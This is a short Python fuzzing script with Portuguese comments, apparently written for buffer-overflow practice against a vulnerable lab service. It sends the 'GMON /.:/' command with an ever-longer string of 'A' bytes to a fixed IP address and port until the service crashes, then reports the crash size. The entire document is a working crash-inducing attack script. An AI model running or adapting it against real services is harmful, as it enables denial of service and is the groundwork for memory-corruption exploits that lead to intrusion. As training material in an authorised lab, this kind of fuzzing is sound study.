import socket
import time

target = "192.168.0.15"
port = 9999

buffer = b"A" * 100
step = 100

while True:
    try:
        print(f"[*] Testando com {len(buffer)} bytes")

        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((target, port))

        banner = s.recv(1024)
        if not banner:
                print("[!] Sem banner. Serviço pode ter crashado.")

        s.send(b"GMON /.:/ " + buffer + b"\r\n")
        response = s.recv(1024)

        if not response:
                print("[!] Sem resposta no PASS. Possível crash.")

        s.close()
        buffer += b"A" * step
        time.sleep(1)

    except Exception as e:
        print(f"[!] Exceção detectada. Possível crash em {len(buffer)} bytes")
        print("Erro:", e)
        break
